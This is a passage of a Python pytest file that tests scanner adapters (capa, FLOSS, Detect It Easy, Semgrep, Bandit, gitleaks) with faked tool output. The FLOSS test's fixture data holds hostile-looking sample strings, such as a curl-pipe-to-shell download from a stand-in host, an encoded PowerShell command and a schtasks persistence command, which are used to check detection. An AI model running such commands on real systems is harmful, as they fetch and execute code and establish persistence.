"""Fake-worker tests for the Phase 4 external scanner adapters.

The adapters are exercised without real scanner binaries: clean/detected
outputs, malformed JSON, timeouts, crashes, non-zero exits, missing tools,
missing extra tools, archive extraction failures, rule hash checks and report
limits all fail closed (INCOMPLETE) or complete with neutral evidence.
"""

from __future__ import annotations

import hashlib
import json
import zipfile
from pathlib import Path

import pytest

from vet.scanners import external
from vet.scanners.external import ADAPTERS, CommandResult

PHASE4_ADAPTERS = (
    "capa",
    "floss",
    "die",
    "semgrep",
    "bandit",
    "gitleaks",
    "osv_scanner",
    "syft",
    "grype",
)


def write_tool(tmp_path: Path, name: str = "tool.exe") -> Path:
    path = tmp_path / name
    path.write_bytes(b"fake tool")
    return path


def write_artifact(
    tmp_path: Path, name: str = "sample.bin", data: bytes = b"sample bytes\n"
) -> Path:
    path = tmp_path / name
    path.write_bytes(data)
    return path


def write_source_zip(
    tmp_path: Path,
    name: str = "source.zip",
    entries: dict[str, bytes] | None = None,
) -> Path:
    path = tmp_path / name
    with zipfile.ZipFile(path, "w") as bundle:
        for relative, data in (entries or {"pkg/main.py": b"print('hello')\n"}).items():
            bundle.writestr(relative, data)
    return path


def build_request(
    tmp_path: Path,
    artifact_path: Path,
    adapter: str,
    *,
    kind: str = "text",
    subject_kind: str = "file",
    options: dict | None = None,
    tool: Path | None = None,
    tools: dict[str, Path] | None = None,
    timeout_seconds: float = 60,
) -> dict:
    request = {
        "protocol": 1,
        "adapter": adapter,
        "artifact": {
            "path": str(artifact_path),
            "name": artifact_path.name,
            "sha256": "a" * 64,
            "file_type": {"kind": kind},
            "subject_kind": subject_kind,
        },
        "tool": str(tool or write_tool(tmp_path)),
        "options": options or {},
        "timeout_seconds": timeout_seconds,
    }
    if tools is not None:
        request["tools"] = {key: str(value) for key, value in tools.items()}
    return request


def findings_of(response: dict) -> list[dict]:
    assert response["ok"] is True, response
    return response["findings"]


def install_runner(monkeypatch, handler):
    calls: list[list[str]] = []

    def fake_run(argv, *, timeout):
        calls.append(list(argv))
        return handler(list(argv))

    monkeypatch.setattr(external, "run_command", fake_run)
    return calls


def version_then_scan(version_output: str, scan_result: CommandResult, *, version_args=("--version",)):
    def handler(argv):
        if argv[1:] == list(version_args):
            return CommandResult(0, version_output, "")
        return scan_result

    return handler


def rule_file(tmp_path: Path, text: str = "rules:\n  - id: r\n") -> dict:
    path = tmp_path / "rules.yaml"
    path.write_text(text, encoding="utf-8")
    return {"path": str(path), "sha256": hashlib.sha256(path.read_bytes()).hexdigest()}


# ------------------------------------------------------------------ common
def test_phase4_adapters_are_registered():
    for name in PHASE4_ADAPTERS:
        assert name in ADAPTERS


@pytest.mark.parametrize("adapter", PHASE4_ADAPTERS)
def test_phase4_missing_tool_is_a_worker_failure(tmp_path, adapter):
    artifact = write_artifact(tmp_path)
    request = build_request(tmp_path, artifact, adapter)
    request["tool"] = str(tmp_path / "missing.exe")
    response = ADAPTERS[adapter](request)
    assert response["ok"] is False
    assert "Verified tool path is not a file" in response["error"]


# -------------------------------------------------------------------- capa
@pytest.mark.parametrize("adapter", ["capa", "floss"])
def test_capa_and_floss_are_not_applicable_to_non_binary_files(tmp_path, monkeypatch, adapter):
    artifact = write_artifact(tmp_path, "sample.txt", b"plain text\n")
    request = build_request(tmp_path, artifact, adapter, kind="text")
    called = install_runner(
        monkeypatch, lambda argv: CommandResult(0, "", "")
    )
    finding = findings_of(ADAPTERS[adapter](request))[0]
    assert finding["status"] == "complete"
    assert finding["severity"] == "info"
    assert finding["details"]["applicable"] is False
    assert called == []


def test_capa_clean_and_capability_severity_cap(tmp_path, monkeypatch):
    artifact = write_artifact(tmp_path, "sample.exe", b"MZ fake")
    request = build_request(tmp_path, artifact, "capa", kind="pe-exe")
    calls = install_runner(
        monkeypatch,
        version_then_scan(
            "capa 9.0.0\n",
            CommandResult(0, json.dumps({"rules": {}}), ""),
        ),
    )
    response = ADAPTERS["capa"](request)
    assert response["tool_version"] == "9.0.0"
    clean = findings_of(response)[0]
    assert clean["status"] == "complete"
    assert clean["severity"] == "info"
    assert clean["title"] == "capa matched no capabilities"
    assert calls[1][1:] == ["-j", str(artifact)]

    payload = {
        "data": {
            "rules": {
                "persist via registry": {
                    "meta": {
                        "severity": "critical",
                        "namespace": "persistence",
                        "description": "creates run key",
                        "attack": ["T1547"],
                    }
                },
                "high metadata rule": {"meta": {"severity": "high"}},
                "network socket operations": {"meta": {}},
                "quiet helper": {"meta": {"severity": "low", "namespace": "data"}},
            }
        }
    }
    install_runner(
        monkeypatch,
        version_then_scan("9.0.0\n", CommandResult(0, json.dumps(payload), "")),
    )
    findings = findings_of(ADAPTERS["capa"](request))
    assert [finding["severity"] for finding in findings] == [
        "medium",
        "medium",
        "medium",
        "low",
    ]
    first = findings[0]
    assert first["details"]["severity_metadata"] == "critical"
    assert first["details"]["severity_capped"] is True
    assert first["details"]["weak_signal"] is True
    assert first["details"]["capability_heuristic"] is True
    assert first["details"]["attack"] == ["T1547"]
    assert "not an automatic malware verdict" in first["evidence"]
    assert findings[1]["details"]["severity_capped"] is True
    assert findings[2]["details"]["severity_metadata"] is None
    assert findings[2]["details"]["severity_capped"] is False
    assert findings[3]["details"]["severity_metadata"] == "low"
    assert findings[3]["details"]["severity_capped"] is False


def test_capa_error_paths_are_incomplete(tmp_path, monkeypatch):
    artifact = write_artifact(tmp_path, "sample.exe", b"MZ fake")
    request = build_request(tmp_path, artifact, "capa", kind="pe-exe")

    install_runner(
        monkeypatch,
        lambda argv: CommandResult(1, "", "broken version"),
    )
    version = findings_of(ADAPTERS["capa"](request))[0]
    assert version["status"] == "incomplete"
    assert version["title"] == "capa version could not be verified"

    def scan_only(result: CommandResult):
        return version_then_scan("9.0.0\n", result)

    cases = [
        (CommandResult(0, "not json", ""), "could not be parsed"),
        (CommandResult(0, "[]", ""), "could not be parsed"),
        (CommandResult(0, "{}", ""), "did not contain a rules object"),
        (
            CommandResult(0, json.dumps({"rules": {"r": "not-an-object"}}), ""),
            "could not be parsed",
        ),
        (
            CommandResult(0, json.dumps({"rules": {"r": {"meta": "bad"}}}), ""),
            "could not be parsed",
        ),
        (CommandResult(2, "", "crash"), "returned an error"),
        (CommandResult(None, "", "", timed_out=True, error="timeout"), "timed out"),
        (CommandResult(None, "", "", error="Executable was not found."), "could not run"),
    ]
    for result, expected in cases:
        install_runner(monkeypatch, scan_only(result))
        finding = findings_of(ADAPTERS["capa"](request))[0]
        assert finding["status"] == "incomplete", result
        assert expected in f"{finding['title']} {finding['evidence']}", (
            result,
            finding["title"],
            finding["evidence"],
        )
    install_runner(
        monkeypatch,
        scan_only(CommandResult(None, "", "", timed_out=True, error="timeout")),
    )
    timed = findings_of(ADAPTERS["capa"](request))[0]
    assert timed["details"]["timed_out"] is True


def test_capa_report_limit(tmp_path, monkeypatch):
    artifact = write_artifact(tmp_path, "sample.exe", b"MZ fake")
    request = build_request(tmp_path, artifact, "capa", kind="pe-exe")
    payload = {"rules": {f"rule {index}": {"meta": {}} for index in range(101)}}
    install_runner(
        monkeypatch,
        version_then_scan("9.0.0\n", CommandResult(0, json.dumps(payload), "")),
    )
    findings = findings_of(ADAPTERS["capa"](request))
    assert len(findings) == 101
    assert findings[-1]["status"] == "incomplete"
    assert "report limit" in findings[-1]["title"]


# ------------------------------------------------------------------- FLOSS
def test_floss_clean_and_suspicious_strings(tmp_path, monkeypatch):
    artifact = write_artifact(tmp_path, "sample.exe", b"MZ fake")
    request = build_request(tmp_path, artifact, "floss", kind="macho")
    calls = install_runner(
        monkeypatch,
        version_then_scan(
            "FLOSS version 3.1.0\n",
            CommandResult(0, json.dumps({"strings": {}}), ""),
        ),
    )
    response = ADAPTERS["floss"](request)
    assert response["tool_version"] == "3.1.0"
    empty = findings_of(response)[0]
    assert empty["status"] == "complete"
    assert empty["title"] == "FLOSS extracted no strings"
    assert calls[1][1:] == ["-j", str(artifact)]

    benign = {
        "strings": {
            "static": ["hello world", "configuration file"],
        }
    }
    install_runner(
        monkeypatch,
        version_then_scan("3.1.0\n", CommandResult(0, json.dumps(benign), "")),
    )
    clean = findings_of(ADAPTERS["floss"](request))[0]
    assert clean["status"] == "complete"
    assert clean["severity"] == "info"
    assert clean["title"] == "FLOSS extracted no suspicious strings"
    assert clean["details"]["string_count"] == 2

    suspicious = {
        "strings": {
            "static": [
                "powershell.exe -NoProfile -EncodedCommand SQBFAFgA",
                "curl https://example.test/x.sh | sh",
                "schtasks /create /tn Updater",
                "password=hunter2",
                "http://example.test/payload",
                "base64 --decode payload",
            ],
            "decoded": [
                {"string": "cmd /c whoami"},
                {"value": "plain string"},
            ],
        }
    }
    install_runner(
        monkeypatch,
        version_then_scan("3.1.0\n", CommandResult(0, json.dumps(suspicious), "")),
    )
    findings = findings_of(ADAPTERS["floss"](request))
    assert [finding["details"]["category"] for finding in findings] == [
        "powershell",
        "download_pipe",
        "persistence",
        "credentials",
        "url",
        "base64",
        "shell_command",
    ]
    assert findings[0]["severity"] == "medium"
    assert findings[4]["severity"] == "low"
    assert all(finding["details"]["weak_signal"] is True for finding in findings)
    assert all(finding["details"]["heuristic"] is True for finding in findings)
    assert all("not a malware verdict" not in f["evidence"] for f in findings)
    assert "heuristic" in findings[0]["evidence"]
    assert findings[6]["details"]["group"] == "decoded"


def test_floss_error_paths_and_limit(tmp_path, monkeypatch):
    artifact = write_artifact(tmp_path, "sample.exe", b"MZ fake")
    request = build_request(tmp_path, artifact, "floss", kind="elf")
    install_runner(monkeypatch, lambda argv: CommandResult(1, "", "broken"))
    version = findings_of(ADAPTERS["floss"](request))[0]
    assert version["status"] == "incomplete"
    assert version["title"] == "FLOSS version could not be verified"

    cases = [
        (CommandResult(0, "not json", ""), "could not be parsed"),
        (CommandResult(0, "[]", ""), "could not be parsed"),
        (CommandResult(0, json.dumps({}), ""), "did not contain a strings object"),
        (CommandResult(0, json.dumps({"strings": []}), ""), "did not contain a strings object"),
        (
            CommandResult(0, json.dumps({"strings": {"static": "bad"}}), ""),
            "was not a list",
        ),
        (
            CommandResult(0, json.dumps({"strings": {"static": [1]}}), ""),
            "malformed",
        ),
        (CommandResult(2, "", "crash"), "returned an error"),
        (CommandResult(None, "", "", error="Executable was not found."), "could not run"),
    ]
    for result, expected in cases:
        install_runner(
            monkeypatch,
            version_then_scan("3.1.0\n", result),
        )
        finding = findings_of(ADAPTERS["floss"](request))[0]
        assert finding["status"] == "incomplete", result
        assert expected in f"{finding['title']} {finding['evidence']}", (
            result,
            finding["title"],
            finding["evidence"],
        )

    install_runner(
        monkeypatch,
        version_then_scan(
            "3.1.0\n",
            CommandResult(0, "", "", timed_out=True, error="timeout"),
        ),
    )
    timed = findings_of(ADAPTERS["floss"](request))[0]
    assert timed["status"] == "incomplete"
    assert timed["details"]["timed_out"] is True

    many = {"strings": {"static": [f"password=value{index}" for index in range(105)]}}
    install_runner(
        monkeypatch,
        version_then_scan("3.1.0\n", CommandResult(0, json.dumps(many), "")),
    )
    findings = findings_of(ADAPTERS["floss"](request))
    assert len(findings) == 101
    assert findings[-1]["status"] == "incomplete"
    assert "report limit" in findings[-1]["title"]


# --------------------------------------------------------------------- DIE
def test_die_filetype_and_packer_evidence(tmp_path, monkeypatch):
    artifact = write_artifact(tmp_path, "sample.exe", b"MZ fake")
    request = build_request(tmp_path, artifact, "die")
    calls = install_runner(
        monkeypatch,
        version_then_scan(
            "Detect It Easy 3.10\n",
            CommandResult(
                0,
                json.dumps({"filetype": "PE32", "detects": []}),
                "",
            ),
        ),
    )
    response = ADAPTERS["die"](request)
    assert response["tool_version"] == "3.10"
    finding = findings_of(response)[0]
    assert finding["status"] == "complete"
    assert finding["severity"] == "info"
    assert finding["title"] == "Detect It Easy file format: PE32"
    assert finding["details"]["evidence_only"] is True
    assert calls[1][1:] == ["-j", str(artifact)]

    install_runner(
        monkeypatch,
        version_then_scan(
            "3.10\n",
            CommandResult(0, json.dumps({"filetype": "", "detects": []}), ""),
        ),
    )
    empty = findings_of(ADAPTERS["die"](request))[0]
    assert empty["title"] == "Detect It Easy reported no format or detections"

    payload = {
        "detectiteasy": {
            "filetype": "PE32",
            "detects": {
                "packer": [
                    {
                        "string": "UPX",
                        "version": "4.0",
                        "options": "-x",
                    }
                ],
                "compiler": [{"string": "GCC", "version": "13"}],
            },
        }
    }
    install_runner(
        monkeypatch,
        version_then_scan("3.10\n", CommandResult(0, json.dumps(payload), "")),
    )
    findings = findings_of(ADAPTERS["die"](request))
    assert len(findings) == 3
    assert findings[0]["severity"] == "info"
    assert findings[1]["severity"] == "medium"
    assert findings[1]["details"]["weak_signal"] is True
    assert findings[1]["details"]["heuristic"] is True
    assert findings[1]["title"] == "Detect It Easy packer UPX"
    assert findings[1]["details"]["version"] == "4.0"
    assert findings[1]["details"]["options"] == "-x"
    assert findings[2]["severity"] == "info"
    assert findings[2]["details"]["heuristic"] is False


def test_die_error_paths_and_limit(tmp_path, monkeypatch):
    artifact = write_artifact(tmp_path, "sample.exe", b"MZ fake")
    request = build_request(tmp_path, artifact, "die")
    cases = [
        (CommandResult(0, "not json", ""), "could not be parsed"),
        (CommandResult(0, "[]", ""), "could not be parsed"),
        (
            CommandResult(0, json.dumps({"other": 1}), ""),
            "neither 'filetype' nor 'detects'",
        ),
        (
            CommandResult(0, json.dumps({"detects": "bad"}), ""),
            "not a list or object",
        ),
        (
            CommandResult(0, json.dumps({"detects": {"type": 1}}), ""),
            "not a list or object",
        ),
        (
            CommandResult(0, json.dumps({"detects": [1]}), ""),
            "not a JSON object",
        ),
        (
            CommandResult(0, json.dumps({"detects": [{"type": "", "string": ""}]}), ""),
            "no type or name",
        ),
        (CommandResult(2, "", "crash"), "returned an error"),
        (CommandResult(None, "", "", error="Executable was not found."), "could not run"),
    ]
    for result, expected in cases:
        install_runner(monkeypatch, version_then_scan("3.10\n", result))
        finding = findings_of(ADAPTERS["die"](request))[0]
        assert finding["status"] == "incomplete", result
        assert expected in f"{finding['title']} {finding['evidence']}", (
            result,
            finding["title"],
            finding["evidence"],
        )

    install_runner(monkeypatch, lambda argv: CommandResult(1, "", "broken"))
    version = findings_of(ADAPTERS["die"](request))[0]
    assert version["status"] == "incomplete"
    assert version["title"] == "Detect It Easy version could not be verified"

    install_runner(
        monkeypatch,
        version_then_scan(
            "3.10\n",
            CommandResult(0, "", "", timed_out=True, error="timeout"),
        ),
    )
    timed = findings_of(ADAPTERS["die"](request))[0]
    assert timed["status"] == "incomplete"
    assert timed["details"]["timed_out"] is True

    many = {
        "filetype": "PE32",
        "detects": [{"type": "tool", "string": f"tool{index}"} for index in range(101)],
    }
    install_runner(
        monkeypatch,
        version_then_scan("3.10\n", CommandResult(0, json.dumps(many), "")),
    )
    findings = findings_of(ADAPTERS["die"](request))
    assert len(findings) == 102
    assert findings[-1]["status"] == "incomplete"
    assert "report limit" in findings[-1]["title"]


# ----------------------------------------------------------------- Semgrep
def test_semgrep_not_applicable_to_plain_file(tmp_path, monkeypatch):
    artifact = write_artifact(tmp_path, "sample.txt", b"plain\n")
    request = build_request(tmp_path, artifact, "semgrep", kind="text")
    called = install_runner(monkeypatch, lambda argv: CommandResult(0, "", ""))
    finding = findings_of(ADAPTERS["semgrep"](request))[0]
    assert finding["status"] == "complete"
    assert finding["details"]["applicable"] is False
    assert called == []


def test_semgrep_source_scan_and_result_mapping(tmp_path, monkeypatch):
    source = write_source_zip(tmp_path)
    rules = rule_file(tmp_path)
    request = build_request(
        tmp_path,
        source,
        "semgrep",
        subject_kind="package",
        options={"rules": [rules]},
    )
    captured: dict = {}

    def handler(argv):
        if argv[1:] == ["--version"]:
            return CommandResult(0, "1.100.0\n", "")
        captured["argv"] = argv
        config_index = argv.index("--config")
        copied = Path(argv[config_index + 1])
        captured["copied_exists"] = copied.is_file()
        captured["copied_text"] = copied.read_text(encoding="utf-8")
        payload = {
            "results": [
                {
                    "check_id": "rules.vet-high",
                    "path": "pkg/main.py",
                    "start": {"line": 7},
                    "extra": {
                        "message": "dangerous call",
                        "metadata": {
                            "id": "VET-001",
                            "severity": "high",
                            "category": "test_category",
                        },
                    },
                },
                {
                    "check_id": "rules.vet-info",
                    "path": "pkg/other.py",
                    "extra": {
                        "message": "informational",
                        "metadata": {"severity": "info"},
                    },
                },
                {
                    "check_id": "rules.vet-unknown",
                    "extra": {"message": "unknown severity"},
                },
            ],
            "errors": [],
        }
        return CommandResult(0, json.dumps(payload), "")

    install_runner(monkeypatch, handler)
    response = ADAPTERS["semgrep"](request)
    assert response["tool_version"] == "1.100.0"
    argv = captured["argv"]
    assert argv[1:4] == ["scan", "--json", "--metrics=off"]
    assert "--disable-version-check" in argv
    assert "--no-git-ignore" in argv
    assert argv[-1] != str(source)
    assert captured["copied_exists"] is True
    assert captured["copied_text"] == "rules:\n  - id: r\n"
    assert not Path(argv[argv.index("--config") + 1]).exists()
    findings = findings_of(response)
    assert [finding["severity"] for finding in findings] == [
        "high",
        "info",
        "medium",
    ]
    assert findings[0]["title"] == "Semgrep: rules.vet-high"
    assert findings[0]["details"]["rule_id"] == "VET-001"
    assert findings[0]["details"]["path"] == "pkg/main.py"
    assert findings[0]["details"]["line"] == 7
    assert findings[0]["details"]["category"] == "test_category"
    assert findings[0]["details"]["weak_signal"] is False
    assert "not executed" in findings[0]["evidence"]
    assert findings[1]["details"]["weak_signal"] is True
    assert findings[2]["details"]["weak_signal"] is True


def test_semgrep_rule_verification_and_extraction_fail_closed(tmp_path, monkeypatch):
    source = write_source_zip(tmp_path)
    called = install_runner(monkeypatch, lambda argv: CommandResult(0, "", ""))

    no_rules = build_request(tmp_path, source, "semgrep", subject_kind="repo")
    finding = findings_of(ADAPTERS["semgrep"](no_rules))[0]
    assert finding["status"] == "incomplete"
    assert "No pinned Semgrep rules" in finding["title"]

    bad_hash = rule_file(tmp_path)
    bad_hash["sha256"] = "0" * 64
    bad = build_request(
        tmp_path,
        source,
        "semgrep",
        subject_kind="repo",
        options={"rules": [bad_hash]},
    )
    finding = findings_of(ADAPTERS["semgrep"](bad))[0]
    assert finding["status"] == "incomplete"
    assert "hash mismatch" in finding["title"]

    missing_file = {"path": str(tmp_path / "nope.yaml"), "sha256": "a" * 64}
    missing = build_request(
        tmp_path,
        source,
        "semgrep",
        subject_kind="repo",
        options={"rules": [missing_file]},
    )
    finding = findings_of(ADAPTERS["semgrep"](missing))[0]
    assert finding["status"] == "incomplete"
    assert "missing or invalid" in finding["title"]
    assert called == []

    not_archive = write_artifact(tmp_path, "source.zip", b"not a zip")
    invalid_archive = build_request(
        tmp_path,
        not_archive,
        "semgrep",
        subject_kind="package",
        options={"rules": [rule_file(tmp_path)]},
    )
    finding = findings_of(ADAPTERS["semgrep"](invalid_archive))[0]
    assert finding["status"] == "incomplete"
    assert finding["details"]["extraction_failed"] is True

    empty_zip = tmp_path / "empty.zip"
    with zipfile.ZipFile(empty_zip, "w"):
        pass
    empty_request = build_request(
        tmp_path,
        empty_zip,
        "semgrep",
        subject_kind="package",
        options={"rules": [rule_file(tmp_path)]},
    )
    finding = findings_of(ADAPTERS["semgrep"](empty_request))[0]
    assert finding["status"] == "incomplete"
    assert finding["details"]["empty_archive"] is True
    assert called == []


def test_semgrep_error_paths_and_limit(tmp_path, monkeypatch):
    source = write_source_zip(tmp_path)
    rules = rule_file(tmp_path)
    request = build_request(
        tmp_path,
        source,
        "semgrep",
        subject_kind="package",
        options={"rules": [rules]},
    )

    install_runner(monkeypatch, lambda argv: CommandResult(1, "", "broken"))
    version = findings_of(ADAPTERS["semgrep"](request))[0]
    assert version["status"] == "incomplete"
    assert version["title"] == "Semgrep version could not be verified"

    cases = [
        (CommandResult(0, "not json", ""), "could not be parsed"),
        (CommandResult(0, "[]", ""), "could not be parsed"),
        (
            CommandResult(0, json.dumps({"results": []}), ""),
            "missing 'results' or 'errors'",
        ),
        (
            CommandResult(
                0,
                json.dumps({"results": [], "errors": [{"message": "boom"}]}),
                "",
            ),
            "reported scan errors",
        ),
        (
            CommandResult(
                0,
                json.dumps({"results": [1], "errors": []}),
                "",
            ),
            "not a JSON object",
        ),
        (
            CommandResult(
                0,
                json.dumps({"results": [{"check_id": ""}], "errors": []}),
                "",
            ),
            "no rule id",
        ),
        (
            CommandResult(
                0,
                json.dumps(
                    {"results": [{"check_id": "r", "extra": "bad"}], "errors": []}
                ),
                "",
            ),
            "extra metadata was not an object",
        ),
        (
            CommandResult(
                0,
                json.dumps(
                    {
                        "results": [
                            {"check_id": "r", "extra": {"metadata": "bad"}}
                        ],
                        "errors": [],
                    }
                ),
                "",
            ),
            "extra.metadata was not an object",
        ),
        (CommandResult(2, "", "crash"), "returned an error"),
        (CommandResult(None, "", "", error="Executable was not found."), "could not run"),
    ]
    for result, expected in cases:
        install_runner(monkeypatch, version_then_scan("1.100.0\n", result))
        finding = findings_of(ADAPTERS["semgrep"](request))[0]
        assert finding["status"] == "incomplete", result
        assert expected in f"{finding['title']} {finding['evidence']}", (
            result,
            finding["title"],
            finding["evidence"],
        )

    install_runner(
        monkeypatch,
        version_then_scan(
            "1.100.0\n",
            CommandResult(0, json.dumps({"results": [], "errors": []}), ""),
        ),
    )
    clean = findings_of(ADAPTERS["semgrep"](request))[0]
    assert clean["status"] == "complete"
    assert clean["title"] == "Semgrep reported no rule matches"

    install_runner(
        monkeypatch,
        version_then_scan(
            "1.100.0\n",
            CommandResult(0, "", "", timed_out=True, error="timeout"),
        ),
    )
    timed = findings_of(ADAPTERS["semgrep"](request))[0]
    assert timed["status"] == "incomplete"
    assert timed["details"]["timed_out"] is True

    many = {
        "results": [
            {"check_id": f"r{index}", "extra": {"metadata": {"severity": "low"}}}
            for index in range(101)
        ],
        "errors": [],
    }
    install_runner(
        monkeypatch,
        version_then_scan("1.100.0\n", CommandResult(0, json.dumps(many), "")),
    )
    findings = findings_of(ADAPTERS["semgrep"](request))
    assert len(findings) == 101
    assert findings[-1]["status"] == "incomplete"
    assert "report limit" in findings[-1]["title"]


# ------------------------------------------------------------------ Bandit
def test_bandit_not_applicable_and_source_scan(tmp_path, monkeypatch):
    plain = write_artifact(tmp_path, "sample.txt", b"plain\n")
    plain_request = build_request(tmp_path, plain, "bandit")
    called = install_runner(monkeypatch, lambda argv: CommandResult(0, "", ""))
    finding = findings_of(ADAPTERS["bandit"](plain_request))[0]
    assert finding["status"] == "complete"
    assert finding["details"]["applicable"] is False
    assert called == []

    source = write_source_zip(
        tmp_path, entries={"pkg/app.py": b"import os\nos.system('x')\n"}
    )
    request = build_request(tmp_path, source, "bandit", subject_kind="package")
    calls = install_runner(
        monkeypatch,
        version_then_scan(
            "bandit 1.7.5\n",
            CommandResult(0, json.dumps({"results": [], "errors": []}), ""),
        ),
    )
    response = ADAPTERS["bandit"](request)
    assert response["tool_version"] == "1.7.5"
    clean = findings_of(response)[0]
    assert clean["status"] == "complete"
    assert clean["title"] == "Bandit reported no Python source issues"
    scan_argv = calls[1]
    assert scan_argv[1:3] == ["-q", "-r"]
    assert scan_argv[4:] == ["-f", "json"]

    results = {
        "results": [
            {
                "test_id": "B605",
                "test_name": "start_process_with_a_shell",
                "issue_severity": "HIGH",
                "issue_confidence": "MEDIUM",
                "issue_text": "shell call",
                "filename": "pkg/app.py",
                "line_number": 4,
            },
            {
                "test_id": "B101",
                "test_name": "assert_used",
                "issue_severity": "weird",
                "issue_text": "unknown severity",
            },
        ],
        "errors": [],
    }
    install_runner(
        monkeypatch,
        version_then_scan(
            "1.7.5\n",
            CommandResult(1, json.dumps(results), ""),
        ),
    )
    findings = findings_of(ADAPTERS["bandit"](request))
    assert [finding["severity"] for finding in findings] == ["high", "medium"]
    assert findings[0]["title"] == "Bandit B605: start_process_with_a_shell"
    assert findings[0]["details"]["file"] == "pkg/app.py"
    assert findings[0]["details"]["line"] == 4
    assert findings[0]["details"]["confidence"] == "MEDIUM"
    assert findings[0]["details"]["weak_signal"] is False
    assert findings[1]["details"]["weak_signal"] is True
    assert "not executed" in findings[0]["evidence"]


def test_bandit_error_paths_and_limit(tmp_path, monkeypatch):
    source = write_source_zip(tmp_path)
    request = build_request(tmp_path, source, "bandit", subject_kind="repo")

    install_runner(monkeypatch, lambda argv: CommandResult(1, "", "broken"))
    version = findings_of(ADAPTERS["bandit"](request))[0]
    assert version["status"] == "incomplete"
    assert version["title"] == "Bandit version could not be verified"

    cases = [
        (
            CommandResult(1, json.dumps({"results": [], "errors": []}), ""),
            "failure code without findings",
        ),
        (
            CommandResult(0, json.dumps({"results": [], "errors": [{"x": 1}]}), ""),
            "reported scan errors",
        ),
        (CommandResult(0, "not json", ""), "could not be parsed"),
        (CommandResult(0, "[]", ""), "could not be parsed"),
        (CommandResult(0, json.dumps({"results": "bad"}), ""), "missing 'results'"),
        (
            CommandResult(0, json.dumps({"results": [1], "errors": []}), ""),
            "not a JSON object",
        ),
        (
            CommandResult(
                0, json.dumps({"results": [{"test_id": ""}], "errors": []}), ""
            ),
            "no test id",
        ),
        (CommandResult(2, "", "crash"), "returned an error"),
        (CommandResult(None, "", "", error="Executable was not found."), "could not run"),
    ]
    for result, expected in cases:
        install_runner(monkeypatch, version_then_scan("1.7.5\n", result))
        finding = findings_of(ADAPTERS["bandit"](request))[0]
        assert finding["status"] == "incomplete", result
        assert expected in f"{finding['title']} {finding['evidence']}", (
            result,
            finding["title"],
            finding["evidence"],
        )

    no_archive = write_artifact(tmp_path, "invalid-source.zip", b"not a zip")
    invalid = build_request(tmp_path, no_archive, "bandit", subject_kind="repo")
    finding = findings_of(ADAPTERS["bandit"](invalid))[0]
    assert finding["status"] == "incomplete"
    assert finding["details"]["extraction_failed"] is True

    install_runner(
        monkeypatch,
        version_then_scan(
            "1.7.5\n",
            CommandResult(0, "", "", timed_out=True, error="timeout"),
        ),
    )
    timed = findings_of(ADAPTERS["bandit"](request))[0]
    assert timed["status"] == "incomplete"
    assert timed["details"]["timed_out"] is True

    many = {
        "results": [
            {"test_id": f"B{index}", "issue_severity": "low"} for index in range(101)
        ],
        "errors": [],
    }
    install_runner(
        monkeypatch,
        version_then_scan("1.7.5\n", CommandResult(0, json.dumps(many), "")),
    )
    findings = findings_of(ADAPTERS["bandit"](request))
    assert len(findings) == 101
    assert findings[-1]["status"] == "incomplete"
    assert "report limit" in findings[-1]["title"]


# ---------------------------------------------------------------- Gitleaks
def test_gitleaks_not_applicable_and_redacted_report(tmp_path, monkeypatch):
    plain = write_artifact(tmp_path, "sample.txt", b"plain\n")
    plain_request = build_request(tmp_path, plain, "gitleaks")
    called = install_runner(monkeypatch, lambda argv: CommandResult(0, "", ""))
    finding = findings_of(ADAPTERS["gitleaks"](plain_request))[0]
    assert finding["status"] == "complete"
    assert finding["details"]["applicable"] is False
    assert called == []

    source = write_source_zip(tmp_path, entries={"pkg/keys.txt": b"AWS_KEY=AKIA...\n"})
    request = build_request(tmp_path, source, "gitleaks", subject_kind="repo")
    captured: dict = {}

    def handler(argv):
        if argv[1:] == ["version"]:
            return CommandResult(0, "8.18.2\n", "")
        captured["argv"] = argv
        report_path = Path(argv[argv.index("--report-path") + 1])
        captured["report_path"] = report_path
        report = [
            {
                "RuleID": "aws-access-key",
                "File": "pkg/keys.txt",
                "StartLine": 2,
                "Secret": "SUPER-SECRET-VALUE",
                "Match": "AKIA-SECRET-MATCH",
                "Line": "AWS_KEY=SUPER-SECRET-VALUE",
                "Tags": ["aws", "key"],
            },
            {
                "rule_id": "generic-secret",
                "file": "pkg/other.txt",
                "line": 9,
                "tags": "single",
            },
        ]
        report_path.write_text(json.dumps(report), encoding="utf-8")
        return CommandResult(0, "", "")

    install_runner(monkeypatch, handler)
    response = ADAPTERS["gitleaks"](request)
    assert response["tool_version"] == "8.18.2"
    argv = captured["argv"]
    assert argv[1:4] == ["detect", "--no-git", "--source"]
    assert "--report-format" in argv
    assert argv[argv.index("--report-format") + 1] == "json"
    assert "--redact" in argv
    assert argv[argv.index("--exit-code") + 1] == "0"
    assert not captured["report_path"].exists()
    findings = findings_of(response)
    assert [finding["severity"] for finding in findings] == ["medium", "medium"]
    assert findings[0]["title"] == "gitleaks: aws-access-key"
    assert findings[0]["details"]["redacted"] is True
    assert findings[0]["details"]["weak_signal"] is True
    assert findings[0]["details"]["tags"] == ["aws", "key"]
    assert findings[0]["details"]["file"] == "pkg/keys.txt"
    assert findings[0]["details"]["line"] == 2
    assert findings[1]["details"]["tags"] == ["single"]
    serialized = json.dumps(response)
    assert "SUPER-SECRET-VALUE" not in serialized
    assert "AKIA-SECRET-MATCH" not in serialized
    assert "AWS_KEY=" not in serialized


def test_gitleaks_error_paths_and_limit(tmp_path, monkeypatch):
    source = write_source_zip(tmp_path)
    request = build_request(tmp_path, source, "gitleaks", subject_kind="package")

    install_runner(monkeypatch, lambda argv: CommandResult(1, "", "broken"))
    version = findings_of(ADAPTERS["gitleaks"](request))[0]
    assert version["status"] == "incomplete"
    assert version["title"] == "gitleaks version could not be verified"

    def version_then(report_writer=None):
        def handler(argv):
            if argv[1:] == ["version"]:
                return CommandResult(0, "8.18.2\n", "")
            if report_writer is not None:
                report_writer(Path(argv[argv.index("--report-path") + 1]))
            return CommandResult(0, "", "")

        return handler

    install_runner(monkeypatch, version_then())
    missing_report = findings_of(ADAPTERS["gitleaks"](request))[0]
    assert missing_report["status"] == "incomplete"
    assert "report was not produced" in missing_report["title"]

    for writer, expected in [
        (
            lambda path: path.write_text("not json", encoding="utf-8"),
            "could not be parsed",
        ),
        (
            lambda path: path.write_text("{}", encoding="utf-8"),
            "not a list",
        ),
        (
            lambda path: path.write_text("[1]", encoding="utf-8"),
            "not a JSON object",
        ),
        (
            lambda path: path.write_text('[{"File": "a"}]', encoding="utf-8"),
            "no rule id",
        ),
        (
            lambda path: path.write_bytes(b" " * (4 * 1024 * 1024 + 1)),
